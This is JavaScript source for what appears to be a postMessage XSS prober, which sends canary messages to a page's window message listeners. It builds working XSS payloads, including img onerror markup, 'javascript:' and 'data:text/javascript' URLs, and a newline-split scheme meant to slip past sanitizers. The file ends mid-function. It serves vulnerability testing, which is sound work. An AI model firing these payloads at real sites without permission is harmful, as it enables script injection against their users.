'use strict';

/*
 * Active prober: a bug-hunter pass on top of the passive hooks.
 *
 * For every weak/no-guard window message listener it sends canary messages
 * that try to reach XSS sinks:
 *   - shapes learned from observed messages (same keys, canary values)
 *   - routing type candidates taken from listener source literals and from
 *     string literals extracted out of the page's loaded scripts
 *   - object, JSON-string and raw-payload encodings
 *   - inert token, <img onerror> and JS statement payloads
 *
 * A finding whose value contains the token is a confirmed probe flow; if the
 * token is later read back from window.__mhx, JavaScript execution is proven.
 */

const ROUTING_KEYS = {
  type: 1, action: 1, event: 1, cmd: 1, command: 1, eventType: 1,
  messageType: 1, name: 1, kind: 1, op: 1, method: 1
};

const SINK_KEYS = [
  'html', 'script', 'code', 'evalString', 'js', 'javascript', 'content',
  'url', 'href', 'src', 'callback', 'fn', 'template', 'text', 'body',
  'message', 'payload', 'value', 'detail', 'params', 'args'
];

const STYLES = ['plain', 'html', 'js'];

function token() {
  return 'MHX' + Date.now().toString(36) + Math.random().toString(36).slice(2, 8);
}

function base64(s) {
  try { return Buffer.from(String(s), 'utf8').toString('base64'); } catch (e) {}
  try { return btoa(unescape(encodeURIComponent(String(s)))); } catch (e) {}
  return '';
}

// window.name survives same-tab navigation, so an executed token is still
// readable after a later probe navigates the page away. Keep the marker
// namespaced and parse only tokens from the current probe build.
function nameTag(tok) {
  return "try{window.name=(window.name||'')+'~MHX:" + tok + ";';}catch(e){};";
}

function styleValue(style, tok) {
  if (style === 'html') return safeHtml(tok);
  // `javascript:` is a valid JS label, so this string executes both when it
  // reaches eval/script sinks and when an unknown field is used as a URL
  // (`location = data.param`). The old `;try{...}` form only covered JS sinks;
  // HTML/URL assignments on unknown fields navigated the page away instead.
  if (style === 'js' || style === 'mutation') return 'javascript:try{window.name=(window.name||\'\')+\'~MHX:' + tok + ';\';}catch(e){};(window.__mhxA=window.__mhxA||[]).concat(\'' + tok + '\');//';
  // Plain values are inert discovery payloads. A `#` fragment keeps an unknown
  // URL field from navigating the tab away before later styles can run.
  return '#mh-' + tok;
}

// Self-contained expression that survives being wrapped as `(EXPR)({})` by
// callback-style handlers (eval('(' + input + ')(args)')). It must not end in
// a line comment, otherwise the wrapping call swallows the closing paren.
function jsExpr(tok, wrapped) {
  var e = "(function(){" + nameTag(tok) + "window.__mhxA=(window.__mhxA||[]).concat('" + tok +
    "');return function(){}})()";
  return wrapped ? e : e;
}

function htmlPayload(tok) {
  return '<img src=x onerror="' + nameTag(tok) + 'window.__mhxA=(window.__mhxA||[]).concat(\'' + tok + '\')">';
}

// A leading `#` keeps the markup inert when the same field is used as a URL
// (`location = data.param` only changes the fragment), while innerHTML,
// document.write and attribute sinks still parse the <img> and run onerror.
function safeHtml(tok) {
  return '#' + htmlPayload(tok);
}

// The scheme is split with a newline. Browsers strip tabs/newlines while
// parsing the URL, so this executes directly; a one-pass sanitizer that
// removes `javascript:` and then strips control characters turns it into
// `javascript:javascript:CODE`, which also executes (`javascript:` is a label).
function jsUrlBypass(tok) {
  return 'java\nscript:java\nscript:' + jsCodeBody(tok);
}

function jsCodeBody(tok) {
  return nameTag(tok) +
    'try{opener.__mhxA=(opener.__mhxA||[]).concat(\'' + tok + '\')}catch(e){};' +
    'try{parent.__mhxA=(parent.__mhxA||[]).concat(\'' + tok + '\')}catch(e){};' +
    'try{window.__mhxA=(window.__mhxA||[]).concat(\'' + tok + '\')}catch(e){};void 0';
}

function dataJsPayload(tok) {
  return 'data:text/javascript,' + encodeURIComponent(nameTag(tok) +
    '(window.__mhxA=(window.__mhxA||[]).concat(\'' + tok + '\'))');
}

function isSrcKey(k) {
  return /^(src|source|scriptsrc|import)$/i.test(String(k || ''));
}

function isUrlKey(k) {
  return /url|href|location|redirect|followupurl|captchasiteurl|endpoint|link|targeturl|baseurl|next/i.test(String(k || ''));
}

// URL-valued fields only get an executable payload in the js/mutation styles.
// Plain/html get an inert javascript: URL so a redirect sink cannot navigate
// the page away and wipe the sentinel before the runner reads it.
function urlValue(key, style, tok) {
  if (isSrcKey(key)) {
    return (style === 'js' || style === 'mutation') ? dataJsPayload(tok) : 'about:blank#mh-' + tok;
  }
  if (style === 'js' || style === 'mutation') return jsUrlBypass(tok);
  // Hash-only URL: keeps the token in the value for sink attribution without
  // navigating the page away before the executed-token readback.
  return '#mh-' + tok;
}

const HINT_BOOL = { newtab: false, resizable: true, withcredentials: true, success: true, error: false };

function hintValue(key, style, tok, eq) {
  if (eq && Object.prototype.hasOwnProperty.call(eq, key)) return eq[key];
  var k = String(key).toLowerCase();
  if (HINT_BOOL[k] !== undefined) return HINT_BOOL[k];
  if (k === 'fonts') return ['//mh-probe.test/poc.css'];
  if (/^(func|input|style|styles)$/.test(k)) return jsExpr(tok, true);
  if (/^(eval|evalstring|code|js|javascript|exec|execute)$/.test(k)) return jsExpr(tok, false);
  if (isSrcKey(k) || isUrlKey(k)) return urlValue(k, style, tok);
  if (/html|markup|title|desc|description|newbal|content|body|text|template|__deepseekcodeblock|innerhtml|outerhtml/.test(k)) {
    return safeHtml(tok);
  }
  return styleValue(style, tok);
}

function collectHints(listeners) {
  const keys = [];
  const eq = {};
  const neq = {};
  const num = {};
  const cases = [];
  const paths = [];
  const seen = {};
  const seenPath = {};
  let routeKey = '';
  let dispatch = false;
  let dispatchKey = '';
  const dispatchValues = [];
  for (const l of listeners || []) {
    const h = l.hints;
    if (!h) continue;
    if (h.dispatch) dispatch = true;
    if (!dispatchKey && h.dispatchKey) dispatchKey = h.dispatchKey;
    for (const v of h.dispatchValues || []) {
      if (dispatchValues.indexOf(v) === -1 && dispatchValues.length < 24) dispatchValues.push(v);
    }
    for (const k of h.keys || []) {
      if (!seen[k] && keys.length < 40) { seen[k] = 1; keys.push(k); }
    }
    for (const k of Object.keys(h.eq || {})) {
      if (!(k in eq)) eq[k] = h.eq[k];
      if (h.neq && h.neq[k]) neq[k] = 1;
    }
    for (const k of Object.keys(h.num || {})) {
      if (!(k in num)) num[k] = h.num[k];
    }
    for (const c of h.cases || []) {
      if (cases.indexOf(c) === -1 && cases.length < 12) cases.push(c);
    }
    for (const p of h.paths || []) {
      const j = Array.isArray(p) ? p.join('.') : '';
      if (j && !seenPath[j] && paths.length < 24) { seenPath[j] = 1; paths.push(p); }
    }
    if (!routeKey && h.routeKey) routeKey = h.routeKey;
  }
  if (routeKey && cases.length && !(routeKey in eq)) eq[routeKey] = cases[0];
  return { keys, eq, neq, num, cases, paths, routeKey, dispatch, dispatchKey, dispatchValues };
}

function applyHints(root, style, tok, hints, type, fieldTok) {
  if (!hints || !hints.keys || !hints.keys.length) return root;
  const hasEq = (k) => hints.eq && Object.prototype.hasOwnProperty.call(hints.eq, k);
  const gateValue = (k, prefix) => {
    // `type` is the primary routing key on most buses. The probe's type must
    // win over the first static literal, otherwise every case-b/c probe is
    // sent as case-a and later branches are never reached.
    if (type && k === 'type') return type;
    if (hasEq(k)) return hints.eq[k];
    if (hints.num && Object.prototype.hasOwnProperty.call(hints.num, k)) return hints.num[k];
    // Method-table dispatch: `api[d.method]`, keys are function names.
    if (hints.dispatchKey === k && hints.dispatchValues && hints.dispatchValues.length) return hints.dispatchValues[0];
    // `action`, `cmd`, `name`, `method`... are dispatch gates. When the page
    // has an allowlist (Object.values(u).includes(i.action)), the accepted
    // value is a script literal, so try each ranked type as the gate value.
    if (type && ROUTING_KEYS[k]) return type;
    return hintValue(k, style, fieldTok(prefix + k), null);
  }
  function flatFor(prefix) {
    const flat = {};
    for (const k of hints.keys) flat[k] = gateValue(k, prefix);
    return flat;
  }

  Object.assign(root, flatFor(''));
  if (!root.data || typeof root.data !== 'object') root.data = {};
  if (!root.payload || typeof root.payload !== 'object') root.payload = {};
  Object.assign(root.data, flatFor('data.'));
  Object.assign(root.payload, flatFor('payload.'));

  // Common containers: mktoResponse.data.followUpUrl, styles.input, etc.
  for (const k of hints.keys) {
    if (!/^(mktoresponse|styles|initialconfig|reqdata|config|params|options)$/i.test(k)) continue;
    const boxFor = (prefix) => {
      const base = prefix + k + '.';
      const flat = flatFor(base);
      const box = {};
      for (const kk of hints.keys) box[kk] = flat[kk];
      if (/^mktoresponse$/i.test(k)) {
        const dflat = flatFor(base + 'data.');
        box.for = 'mh';
        box.error = false;
        box.data = {};
        for (const kk of hints.keys) box.data[kk] = dflat[kk];
      }
      if (/^styles$/i.test(k)) box.fonts = ['//mh-probe.test/poc.css'];
      return box;
    };
    root[k] = boxFor('');
    root.data[k] = boxFor('data.');
    root.payload[k] = boxFor('payload.');
  }

  // Full access paths seen in the listener: e.data.styles.input,
  // e.data.payload.initialConfig.baseURL, ...
  for (const p of (hints.paths || [])) {
    if (!Array.isArray(p) || p.length < 2) continue;
    const last = p[p.length - 1];
    // Method calls such as e.data.type.replace(...) are not nested fields.
    if (/^(replace|replaceAll|split|slice|substring|substr|charAt|indexOf|lastIndexOf|startsWith|endsWith|includes|match|matchAll|test|trim|trimStart|trimEnd|toLowerCase|toUpperCase|toString|valueOf|concat|padStart|padEnd|repeat|search|then|catch)$/i.test(last)) continue;
    const at = p.join('.');
    const valFor = (prefix) => {
      // A full access path can end in a gate (`data.payload.cmd`). Keep the
      // accepted/numeric value there; overwriting it with a canary makes
      // every later probe fail the same gate.
      if (hasEq(last)) return hints.eq[last];
      if (hints.num && Object.prototype.hasOwnProperty.call(hints.num, last)) return hints.num[last];
      if (hints.dispatchKey === last && hints.dispatchValues && hints.dispatchValues.length) return hints.dispatchValues[0];
      return hintValue(last, style, fieldTok(prefix + at), null);
    };
    forcePath(root, p, valFor(''));
    forcePath(root.data, p, valFor('data.'));
    forcePath(root.payload, p, valFor('payload.'));
    forcePath(root.params, p, valFor('params.'));
  }
  return root;
}

function buildObject(type, style, tok, skeleton, hints, fieldTok) {
  const base = skeleton && typeof skeleton === 'object' ? clone(skeleton) : {};
  const filled = fillStrings(base, style, tok);
  filled.type = type;
  if (!filled.data || typeof filled.data !== 'object') filled.data = {};
  if (!filled.payload || typeof filled.payload !== 'object') filled.payload = {};
  const rootBroad = broadObject(style, fieldTok, '');
  Object.assign(filled.data, broadObject(style, fieldTok, 'data.'));
  Object.assign(filled.payload, broadObject(style, fieldTok, 'payload.'));
  // Some buses read the payload at the top level.
  for (const k of SINK_KEYS) if (filled[k] == null) filled[k] = rootBroad[k];
  return applyHints(filled, style, tok, hints, type, fieldTok);
}

function clone(v) {
  try { return JSON.parse(JSON.stringify(v)); } catch (e) { return v; }
}

function pathParts(path) {
  return String(path || '')
    .replace(/^e\.data\.?/, '')
    .replace(/\[(\d+)\]/g, '.$1')
    .split('.')
    .filter(Boolean);
}

function setPath(root, parts, value) {
  let cur = root;
  for (let i = 0; i < parts.length; i++) {
    const k = parts[i];
    if (i === parts.length - 1) {
      if (cur[k] == null || typeof cur[k] !== 'object') cur[k] = value;
      return;
    }
    if (cur[k] == null || typeof cur[k] !== 'object') cur[k] = /^\d+$/.test(parts[i + 1]) ? [] : {};
    cur = cur[k];
  }
}

function forcePath(root, parts, value) {
  if (!root || typeof root !== 'object' || !parts || !parts.length) return;
  let cur = root;
  for (let i = 0; i < parts.length; i++) {
    const k = parts[i];
    if (i === parts.length - 1) { cur[k] = value; return; }
    if (!cur[k] || typeof cur[k] !== 'object') cur[k] = {};
    cur = cur[k];
  }
}

// Rebuild the key skeleton of an observed message from its flattened leaves.
function skeletonFromMessages(messages) {
  let best = null;
  let bestN = 0;
  for (const m of messages || []) {
    const leaves = m.leaves || [];
    if (leaves.length > bestN) { bestN = leaves.length; best = leaves; }
  }
  if (!best) return {};
  const root = {};
  for (const leaf of best) {
    if (leaf.path === 'e.data' && String(leaf.value || '').charAt(0) === '{') continue;
    const parts = pathParts(leaf.path);
    if (!parts.length) continue;
    setPath(root, parts, leaf.value);
  }
  return root;
}

function fillStrings(obj, style, tok) {
  if (obj == null) return obj;
  if (typeof obj === 'string') return styleValue(style, tok);
  if (typeof obj === 'number') return 1;
  if (typeof obj === 'boolean') return true;
  if (Array.isArray(obj)) return obj.map((v) => fillStrings(v, style, tok));
  if (typeof obj === 'object') {
    const out = {};
    for (const k of Object.keys(obj)) {
      if (ROUTING_KEYS[k] && typeof obj[k] === 'string') out[k] = obj[k];
      else out[k] = fillStrings(obj[k], style, tok);
    }
    return out;
  }
  return obj;
}

function broadObject(style, fieldTok, prefix) {
  const o = { id: fieldTok(prefix + 'id') };
  for (const k of SINK_KEYS) {
    const t = fieldTok(prefix + k);
    o[k] = (isSrcKey(k) || isUrlKey(k)) ? urlValue(k, style, t) : styleValue(style, t);
  }
  return o;
}

// One token per (container, field), so a sink hit is attributed to the leaf
// the handler actually read instead of every leaf that shares a broad payload.
function makeFieldTokens(baseTok, label, channel, tokens) {
  const cache = {};
  return function (key) {
    const k = String(key == null ? 'value' : key);
    if (cache[k]) return cache[k];
    const safe = k.replace(/[^A-Za-z0-9_$]/g, '').slice(0, 14) || 'v';
    const t = baseTok + 'f' + safe + Math.random().toString(36).slice(2, 5);
    cache[k] = t;
    tokens.push({ type: label, token: t, channel: channel, field: k });
    return t;
  };
}

function typeScore(t) {
  let s = 0;
  if (/inject|exec|eval/i.test(t)) s += 10;
  if (/event|message|msg|cmd|action/i.test(t)) s += 3;
  if (t.indexOf(':') !== -1) s += 2;
  if (t.length <= 60) s += 1;
  if (/^https?:|^\/|\.js$|\.css$|\.png$/i.test(t)) s -= 20;
  return s;
}

function methodScore(m) {
  let s = 0;
  if (/show|help|render|display|open|key|bind/i.test(m)) s += 5;
  if (/^(set|get|on)/i.test(m)) s -= 1;
  if (m.length <= 24) s += 1;
  return s;
}

function suffixScore(s) {
  let x = typeScore(s);
  if (/^[a-z][a-z0-9_\-]{2,40}$/.test(s)) x += 2;
  if (/script|inject|exec|eval|code|html/i.test(s)) x += 4;
  if (s.length > 40) x -= 5;
  return x;
}

// Message buses often build the final type as `${prefix}:${name}` from two
// separate literals (e.g. serverEventPrefix + "inject_script"). Compose them.
// Suffixes that are known to end in an XSS-capable sink are always paired with
// every mirrored bus prefix, so the 12-20 types that get probed include them.
const HOT_SUFFIXES = [
  'inject_script', 'injectScript', 'inject_style', 'injectStyle', 'inject',
  'eval', 'exec', 'execute', 'execute_script', 'run', 'run_script',
  'command', 'navigate', 'redirect', 'action', 'message'
];

function composeTypes(all) {
  const prefixes = new Set();
  const suffixes = new Set();
  for (const raw of all || []) {
    const s = String(raw || '').trim();
    if (!/^[A-Za-z0-9_$][A-Za-z0-9_$.:/\-]{2,90}$/.test(s)) continue;
    if (/_event$/i.test(s) || /_event[:_]/i.test(s)) prefixes.add(s.split(':')[0]);
    const i = s.indexOf(':');
    if (i > 0) {
      prefixes.add(s.slice(0, i));
      const tail = s.slice(i + 1);
      if (tail.length >= 3 && tail.length <= 40) suffixes.add(tail);
    }
    if (/^[a-z][a-z0-9_\-]{2,40}$/.test(s) && /inject|exec|eval|script|run|command|action|navigate|redirect/i.test(s)) {
      suffixes.add(s);
    }
  }
  // client/server prefixes are often mirrored: a_2_b_event <-> b_2_a_event
  for (const p of Array.from(prefixes)) {
    const m = /^([A-Za-z0-9]+)_2_([A-Za-z0-9]+)_event$/i.exec(p);
    if (m) prefixes.add(m[2] + '_2_' + m[1] + '_event');
  }
  const hot = [];
  for (const p of prefixes) {
    if (!/^[A-Za-z0-9]+_2_[A-Za-z0-9]+_event$/i.test(p)) continue;
    for (const s of HOT_SUFFIXES) hot.push(p + ':' + s);
  }
  const pairs = hot;

  const suffixList = Array.from(suffixes)
    .sort((a, b) => suffixScore(b) - suffixScore(a))
    .slice(0, 80);
  for (const p of prefixes) {
    if (!/_event/i.test(p)) continue;
    for (const s of suffixList) {
      if (p && s && s !== p) pairs.push(p + ':' + s);
    }
  }
  // Rank pairs so the 12 that actually get probed are the interesting ones,
  // not just whatever order the bundle literals happened to be in.
  const ranked = pairs.slice(hot.length).sort((a, b) => typeScore(b) - typeScore(a));
  return hot.concat(ranked).slice(0, 240);
}

function collectTypeCandidates(types) {
  const seen = new Set();
  const out = [];
  for (const t of types || []) {
    const v = String(t || '').trim();
    if (v.length < 3 || v.length > 100) continue;
    if (!/[A-Za-z]/.test(v)) continue;
    if (seen.has(v)) continue;
    seen.add(v);
    out.push(v);
  }
  out.sort((a, b) => typeScore(b) - typeScore(a));
  return out.slice(0, 24);
}

function typesFromMessages(messages) {
  const out = [];
  for (const m of messages || []) {
    for (const leaf of m.leaves || []) {
      const parts = pathParts(leaf.path);
      const key = parts[parts.length - 1];
      if (parts.length <= 1) continue;
      if (!ROUTING_KEYS[key]) continue;
      const v = String(leaf.value || '');
      if (v.length >= 3 && v.length <= 100 && /[A-Za-z]/.test(v)) out.push(v);
    }
  }
  return out;
}

function typesFromListeners(listeners) {
  const out = [];
  for (const l of listeners || []) {
    for (const v of l.literals || []) out.push(v);
  }
  return out;
}

// Message/action allowlists are common gates:
//   if (!Object.values(u).includes(i.action)) return;
// The accepted values live in the constants object in the same bundle, not in
// the listener source, so resolve them here and probe them as gate values.
function allowlistValues(text, out) {
  const re = /Object\.values\(\s*([A-Za-z_$][\w$]*)\s*\)/g;
  let m;
  if (!out.allow) out.allow = [];
  while ((m = re.exec(text))) {
    const name = m[1];
    const decl = new RegExp('(?:var|let|const)\\s+' + name + '\\s*=\\s*\\{').exec(text);
    if (!decl) continue;
    const seg = text.slice(decl.index, decl.index + 5000);
    const sre = /(['"])([A-Za-z0-9_$.:\/\-]{3,60})\1/g;
    let sm;
    let n = 0;
    while ((sm = sre.exec(seg)) && n < 30) {
      const v = sm[2];
      if (/^https?:|\.js$|\.css$|\.png$|^[A-Z_]+$/.test(v)) continue;
      out.push(v);
      out.allow.push(v);
      n++;
    }
  }
}

// Extract quoted literals that look like message/event names from script text.
function typesFromScript(src, out, limit) {
  const text = String(src || '');
  if (!out.methods) out.methods = [];
  allowlistValues(text, out);

  // Function names used by method-dispatch listeners (Reveal[data.method]).
  let fm;
  let reFn = /(?:\.|^)\s*([A-Za-z_$][\w$]*)\s*=\s*function\b/g;
  while ((fm = reFn.exec(text)) && out.methods.length < 80) out.methods.push(fm[1]);
  reFn = /([A-Za-z_$][\w$]*)\s*:\s*function\b/g;
  while ((fm = reFn.exec(text)) && out.methods.length < 160) out.methods.push(fm[1]);
  reFn = /\bfunction\s+([A-Za-z_$][\w$]*)\s*\(/g;
  while ((fm = reFn.exec(text)) && out.methods.length < 240) out.methods.push(fm[1]);

  const re = /(['"`])([A-Za-z0-9_$][A-Za-z0-9_$.:/\-]{4,90})\1/g;
  let m;
  let n = 0;
  const cap = limit || 5000;
  while ((m = re.exec(text)) && n < cap) {
    const v = m[2];
    if (!/^[A-Za-z0-9_$][A-Za-z0-9_$.:/\-]*$/.test(v)) continue;
    if (!/[A-Za-z]/.test(v)) continue;
    if (!/[:]|event|message|inject|cmd|action|init/i.test(v)) continue;
    out.push(v);
    n++;
  }
  return out;
}

function chooseTypes(hints, observed, literal, allow, ranked) {
  // When the listener exposes a concrete routing gate (`action`, `name`,
  // `cmd`, ...), the broad payload already sets it from hints.eq, so extra
  // script-derived type guesses only multiply navigation probes. Gather-free
  // listeners (for example only an origin/messageOrigin check) still need the
  // composed bus names from scripts, otherwise real event types are missed.
  const routeGate = !!(hints && hints.keys && hints.keys.length) && (
    Object.keys((hints && hints.eq) || {}).some((k) => ROUTING_KEYS[k]) ||
    (hints.cases && hints.cases.length && ROUTING_KEYS[hints.routeKey])
  );
  if (routeGate) {
    const pri = [''].concat(
      observed.slice(0, 4),
      allow.slice(0, 6),
      literal.slice(0, 4)
    );
    return Array.from(new Set(pri)).slice(0, 8);
  }
  const pri = [].concat(ranked.slice(0, 18), allow.slice(0, 8), literal.slice(0, 8));
  const types = Array.from(new Set(pri)).slice(0, 18);
  return types.length ? types : [''];
}

function buildProbes({ messages, listeners, extraTypes }) {
  const skeleton = skeletonFromMessages(messages);
  const observed = typesFromMessages(messages);
  const literal = typesFromListeners(listeners);
  const extra = extraTypes || [];
  const allow = (extraTypes && extraTypes.allow) || [];
  const hints = collectHints(listeners);
  const composed = composeTypes([].concat(observed, literal, extra));
  const ranked = collectTypeCandidates([].concat(composed, extra, literal, observed));
  const typeList = chooseTypes(hints, observed, literal, allow, ranked);
  const types = typeList.filter(Boolean);

  const probes = [];
  const tokens = [];
  const origins = [];
  for (const l of listeners || []) {
    const g = l && l.guard;
    if (g && g.bypassOrigin && origins.indexOf(g.bypassOrigin) === -1 && origins.length < 4) {
      origins.push(g.bypassOrigin);
    }
  }
  for (const type of typeList) {
    const label = type || 'generic';
    const tok = token();
    const fieldTok = makeFieldTokens(tok, label, 'external', tokens);
    tokens.push({ type: label, token: tok, channel: 'external' });

    for (const style of STYLES) {
      const obj = buildObject(type, style, tok, skeleton, hints, fieldTok);
      probes.push({ kind: 'object', type, style, channel: 'external', data: obj });
      probes.push({ kind: 'json-string', type, style, channel: 'external', data: JSON.stringify(obj) });
    }

    // Mutated javascript: payload for handlers that strip the scheme once.
    const mutObj = buildObject(type, 'mutation', tok, skeleton, hints, fieldTok);
    probes.push({ kind: 'object', type, style: 'mutation', channel: 'external', data: mutObj });
    probes.push({ kind: 'json-string', type, style: 'mutation', channel: 'external', data: JSON.stringify(mutObj) });

    // Array transport: simple bridges send [type, value].
    for (const style of ['html', 'js']) {
      const arrTok = token();
      tokens.push({ type: label, token: arrTok, channel: 'external' });
      probes.push({
        kind: 'array', type, style, channel: 'external',
        data: [type || '', styleValue(style, arrTok)]
      });
    }

    // base64(JSON) transport: handlers that do JSON.parse(atob(e.data)).
    for (const style of ['html', 'js']) {
      const bTok = token();
      const bFieldTok = makeFieldTokens(bTok, label, 'external', tokens);
      tokens.push({ type: label, token: bTok, channel: 'external' });
      const bObj = buildObject(type, style, bTok, skeleton, hints, bFieldTok);
      probes.push({
        kind: 'json-b64', type, style, channel: 'external',
        data: base64(JSON.stringify(bObj))
      });
    }

    // Same-window delivery path. A handler that only trusts messages whose
    // event.source is itself is not reachable by an attacker, so executions
    // from this channel are reported as self-traffic, not as confirmed XSS.
    const selfTok = token();
    const selfFieldTok = makeFieldTokens(selfTok, label, 'self', tokens);
    tokens.push({ type: label, token: selfTok, channel: 'self' });
    probes.push({
      kind: 'object', type, style: 'js', channel: 'self',
      data: buildObject(type, 'js', selfTok, skeleton, hints, selfFieldTok)
    });
  }

  // Handlers that demand `Object.keys(e.data).length === 1` or read exactly
  // one field never see the broad payload. Send the hint keys as standalone,
  // single-key messages in each encoding the handler may parse.
  const hintKeys = (hints.keys || []).slice(0, 16);
  for (const key of hintKeys) {
    const urlKey = /url|href|location|redirect|endpoint|followup|baseurl|captchasite|src|link|next|action|cmd|method|name/i.test(key);
    // A gate key sent alone satisfies the branch check but leaves the sink
    // value undefined, so a navigation sink jumps to /undefined and destroys
    // the sentinel before the rest of the probe queue runs. Only send a
    // single-key message for a routing gate when it is itself URL-valued.
    const isEqGate = hints.eq && Object.prototype.hasOwnProperty.call(hints.eq, key);
    const isRouteGate = key === hints.routeKey && !/url|href|location|redirect|endpoint|followup|baseurl|captchasite|src|link|next/i.test(key);
    if (isEqGate || isRouteGate) continue;
    for (const style of (urlKey ? ['html', 'js', 'mutation'] : ['html', 'js'])) {
      const oneTok = token();
      tokens.push({ type: 'hint:' + key, token: oneTok, channel: 'external' });
      for (const hintAsObject of [true, false]) {
        const obj = {};
        obj[key] = hintValue(key, style, oneTok, hints.eq);
        probes.push({
          kind: hintAsObject ? 'single-key' : 'single-key-json',
          type: 'hint:' + key, style, channel: 'external',
          data: hintAsObject ? obj : JSON.stringify(obj)
        });
      }
    }
  }

  // switch(e.data.cmd) dispatches: probe every case, not just the first.
  const gateKeys = Object.keys(ROUTING_KEYS).filter((k) => hints.keys.indexOf(k) !== -1);
  for (const c of (hints.cases || []).slice(0, 10)) {
    const cTok = token();
    const cFieldTok = makeFieldTokens(cTok, 'case:' + c, 'external', tokens);
    tokens.push({ type: 'case:' + c, token: cTok, channel: 'external' });
    for (const style of ['html', 'js']) {
      const obj = buildObject('', style, cTok, skeleton, hints, cFieldTok);
      for (const k of gateKeys) {
        if (k === 'type') { obj.type = c; continue; }
        obj[k] = c;
        if (obj.data && typeof obj.data === 'object') obj.data[k] = c;
        if (obj.payload && typeof obj.payload === 'object') obj.payload[k] = c;
      }
      probes.push({ kind: 'case-object', type: 'case:' + c, style, channel: 'external', data: obj });
      probes.push({ kind: 'case-json', type: 'case:' + c, style, channel: 'external', data: JSON.stringify(obj) });
    }
    if (!gateKeys.length) {
      probes.push({ kind: 'case-raw', type: 'case:' + c, style: 'plain', channel: 'external', data: c });
    }
  }

  // Arbitrary method dispatch: register an HTML description via one method,
  // then call every candidate method to trigger the renderer. This covers
  // reveal.js style `Reveal[data.method].apply(Reveal, data.args)` handlers.
  if (hints.dispatch && extraTypes && extraTypes.methods && extraTypes.methods.length) {
    const methods = Array.from(new Set(extraTypes.methods))
      .sort((a, b) => methodScore(b) - methodScore(a))
      .slice(0, 12);
    for (const m of methods) {
      const regTok = token();
      tokens.push({ type: 'dispatch:' + m, token: regTok, channel: 'external' });
      const html = safeHtml(regTok);
      probes.push({
        kind: 'dispatch-register', phase: 1, type: 'dispatch:' + m, channel: 'external',
        data: { method: m, args: [{ key: 'mh', description: html, title: html, text: html }] }
      });
    }
    for (const m of methods) {
      const trigTok = token();
      tokens.push({ type: 'dispatch:' + m, token: trigTok, channel: 'external' });
      probes.push({ kind: 'dispatch-trigger', phase: 2, type: 'dispatch:' + m, channel: 'external', data: { method: m, args: [] } });
    }
  }

  const rawTok = token();
  tokens.push({ type: 'raw', token: rawTok, channel: 'external' });
  for (const style of STYLES) {
    probes.push({ kind: 'raw', style, channel: 'external', data: styleValue(style, rawTok) });
  }
  probes.push({ kind: 'raw', style: 'mutation', channel: 'external', data: styleValue('mutation', rawTok) });

  // javascript:/data: URL probes are navigations. When several are dispatched
  // in one task the browser keeps only the last location assignment, so the
  // expression sends these one per task; mark them for the scheduler.
  for (const p of probes) {
    if (p.channel === 'self' || p.phase === 2) continue;
    p.nav = probeIsNav(p.data);
  }

  return { token: tokens[0].token, tokens, types, hints, origins, probes, skeleton };
}

function probeIsNav(data) {
  let found = false;
  function walk(v, depth) {
    if (found || depth > 8 || v == null) return;
    if (typeof v === 'string') {
      if (/^(?:javascript:|javasjavascript:|data:text\/javascript)/i.test(v)) { found = true; return; }
      if (v.length > 2 && v.length < 200000 && (v.charAt(0) === '{' || v.charAt(0) === '[')) {
        try { walk(JSON.parse(v), depth + 1); } catch (e) {}
      }
      return;
    }
    if (Array.isArray(v)) { for (const x of v) walk(x, depth + 1); return; }
    if (typeof v === 'object') { for (const k of Object.keys(v)) walk(v[k], depth + 1); }
  }
  walk(data, 0);
  return found;
}

// Live-probe scheduler support.
//
// Page timers are throttled to ~1/s in background tabs, so a long queue of
// `javascript:` URL probes paced with setTimeout never drains before the
// sentinel read. These helpers keep the payload lists in the page once and
// let the Node side dispatch one message per CDP call, paced off-page.
function probeInitExpression(probes, origins) {
  const isExternal = (p) => p.channel !== 'self' && p.phase !== 2;
  const ext = probes.filter((p) => isExternal(p) && !p.nav).map((p) => p.data);
  const nav = probes.filter((p) => isExternal(p) && p.nav).map((p) => p.data);
  const later = probes.filter((p) => p.channel !== 'self' && p.phase === 2).map((p) => p.data);
  const self = probes.filter((p) => p.channel === 'self').map((p) => p.data);
  const P = JSON.stringify(origins || []);
  return '(function(){' +
    'var D=' + JSON.stringify(ext) + ',P=' + P + ';' +
    'window.__mhNav=' + JSON.stringify(nav) + ';' +
    'window.__mhLater=' + JSON.stringify(later) + ';' +
    'window.__mhSelf=' + JSON.stringify(self) + ';' +
    'var O=location.origin,H0=location.href;' +
    'var Q=P.slice();' +
    'if(Q.indexOf("http://mh-probe.test")<0)Q.push("http://mh-probe.test");' +
    'if(Q.indexOf(O)<0)Q.push(O);' +
    'var f=document.createElement("iframe");' +
    'try{f.setAttribute("sandbox","allow-scripts");f.style.display="none";document.documentElement.appendChild(f);}catch(e){}' +
    'var src=null;try{src=f.contentWindow;}catch(e){}' +
    'window.__mhSrc=src;window.__mhFrame=f;' +
    'try{window.__mhxA=[];}catch(e){}' +
    'function send(d,o){try{window.dispatchEvent(new MessageEvent("message",{data:d,origin:o,source:src}));}catch(e){}}' +
    // Tagged like the discovery pass: the recording Proxy returns an inert
    // placeholder for fields the payload does not set, so `location = d[key]`
    // changes the hash instead of navigating to /undefined mid-run.
    'try{window.__mhCapTag="probe";}catch(e){}' +
    'for(var i=0;i<D.length;i++){for(var q=0;q<Q.length;q++){send(D[i],Q[q]);}}' +
    'try{window.__mhCapTag="";}catch(e){}' +
    'return JSON.stringify({q:Q,href:H0});' +
  '})()';
}

function probeDispatchExpression(list, index, origin) {
  const name = list === 'nav' ? '__mhNav'
    : list === 'later' ? '__mhLater'
    : list === 'self' ? '__mhSelf'
    : list === 'targeted' ? '__mhTargeted'
    : '__mhTargetedNav';
  return '(function(){try{var a=window.' + name + ',d=a&&a[' + Number(index) + '];' +
    'if(typeof d!=="undefined"){window.__mhCapTag="probe";' +
    'window.dispatchEvent(new MessageEvent("message",{' +
    'data:d,origin:' + JSON.stringify(origin) + ',source:window.__mhSrc||null}));window.__mhCapTag="";}' +
    '}catch(e){}return location.href;})()';
}

// Dynamic discovery pass. One inert message per type, tagged in __mhCapTag.
// The page hooks record every e.data property the handler reads, including
// destructured and computed keys, and JSON.parse results for string transports.
function probeDiscoveryExpression(items) {
  const A = JSON.stringify(items || []);
  return '(function(){var A=' + A + ';' +
    'var Q=["http://mh-probe.test"];try{if(location.origin)Q.push(location.origin);}catch(e){}' +
    'var f=document.createElement("iframe");' +
    'try{f.setAttribute("sandbox","allow-scripts");f.style.display="none";document.documentElement.appendChild(f);}catch(e){}' +
    'var src=null;try{src=f.contentWindow;}catch(e){}' +
